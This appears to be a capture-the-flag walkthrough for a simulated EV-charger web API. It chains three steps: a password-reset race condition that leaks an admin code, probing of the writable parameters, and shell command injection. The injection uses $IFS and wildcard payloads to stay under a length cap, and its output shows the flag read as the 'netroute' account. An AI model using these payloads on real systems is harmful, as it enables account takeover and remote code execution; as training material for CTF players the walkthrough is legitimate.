# Walkthrough

**Step 1.** The account in `README.md` has role `visitor`, and every parameter on
the unit is `Hidden` to it. `GET /api/general/parameters` returns `[]`; every
`GET /api/general/parameter/{id}` returns `403`, including ids that do not exist, so
the id space cannot be mapped from this role either:

```
{"error":"parameter not visible for this role","id":1337,
 "role":"visitor","requires":["service","admin"]}
```

The sign-in form links to `/reset`, which posts to `/api/users/password-reset`:

```
{"username":"visitor"}  200 {"username":"visitor","temporaryPassword":"xxxx-xxxx-xxxx",
                             "expiresIn":600,"sentTo":"the charger display"}
{"username":"admin"}    202 {"username":"admin","expiresIn":600,"sentTo":"+39 *** *** **41"}
{"username":"service"}  409 {"error":"no recovery contact registered for this account"}
```

The corpus says how the code gets to the display and to the SMS gateway:

```
[webd] password reset for visitor: temporary password staged in
       /run/station/pwreset.tmp, delivery via display
[webd] password reset for admin: temporary password staged in
       /run/station/pwreset.tmp, delivery via sms gateway
[ui] display: drawing reset screen from /run/station/pwreset.tmp
[ui] warn: field ticket 2291, technician says the reset code on the display was
     refused for visitor, a second reset a minute later worked fine
```

In the code, a reset generates the temporary password, records it for the account,
writes it to the staging file, and hands delivery to a helper that reads the file. The
display helper takes about 120 ms to draw before it reads, and the guest's response is
whatever it read. An admin reset that writes the file inside that window replaces the
guest's code with its own, and the guest is shown a valid admin code. It is refused as
a guest password, which is the clue in the field ticket, and accepted as admin's.

Fire guest and admin resets together, try every code the guest is shown as the admin
password, and stop at the first that signs in. The reference solver sends sixteen of
each per round and usually wins in the first or second round.

**Step 2.** With an admin session, 349 of the 351 parameters are readable with names
and types. The two that are not are `WebSocketPassword` and `AuthorizationKey`, which
are `WriteOnly`.

Names alone are not enough. Eight parameters are named like somewhere a value could
reach the system, and all eight validate strictly:

```
580 TerminalSubnet   613 NtpServer    627 SyslogTarget   641 RouteTableName
629 TerminalGateway  620 DnsPrimary   634 VpnPeerHost    659 TerminalEgressAllowList
```

Writing `eth0.2$(x)` to each of the 68 writable string parameters separates them in one
pass. The strict ones answer `ERROR: argument not valid`. One answers something else:

```
1337  ERROR: read-only (conditional on another parameter)
```

That names the shape of its own condition without naming the parameter. Ordinary
read-only parameters answer plain `ERROR: read-only`, so the marker carries
information. The dependency is findable by name: `TerminalRouteSuffix` and
`TerminalRouteMode` share thirteen characters, against eight for the next closest
`ReadWrite` parameter. Moving 604 off its default emits a line saying so, and writing
1337 then runs the helper:

```
[ctrl] terminal route mode changed to 1 (route suffix parameter now writable)
[ctrl] running /usr/libexec/station/netroute-init.sh eth0.2
```

The Diagnostics page shows recent `[ctrl]` entries, so the log's role as a record of
helper invocations is visible rather than inferred. Reading it over HTTP wants `Range`
with an absolute offset: a fixed-size tail plus a before/after diff reports old corpus
lines as new, because the window slides as the file grows.

Nothing is rate limited and nothing locks, so a player can probe as much as they like.
Nothing in the store can be broken by writing to it either.

**Step 3.** The value of 1337 is interpolated unquoted into `netroute-init.sh`. The
broker is root, but it runs the helper as `netroute`, an account that owns nothing and
can read the commissioning record and nothing else. No space survives the filter, so
`$IFS` replaces it, and values are capped at 20 characters (`maxLength` in the
listing; longer values answer `ERROR: out of range`). The obvious payload is 36
characters, so paths are spelled with wildcards, and `$IFS` loses its braces wherever
the next character is not a letter, digit or underscore. The helper runs with `/` as
its working directory, and echoes its whole argument list, so a multi-word result comes
back intact:

```
value = a$(id)
  netroute-init: invoked with 3 arg(s): auid=998(netroute) gid=998(netroute) ...

value = a$(ls$IFS/etc/st*)
  netroute-init: invoked with 9 arg(s): aconnectors.conf flag hostname network ...

value = a$(cat$IFS/*/*/flag)
  netroute-init: invoked with 1 arg(s): aWPCTF{...}
```

`/*/*/flag` matches `/etc/station/flag` and nothing else on the image, which
`a$(ls$IFS/*/*/flag)` confirms before reading it. `/e*/s*/f*` and `*/*/flag` also fit.

`README.md` does not say where the flag is. It can be found by listing `/etc` and
then the station's own directory once you have execution, which is what the reference
solver does, or from the corpus line
`[factory] commissioning record sealed under /etc/station/ (mode 0600, root only)`.
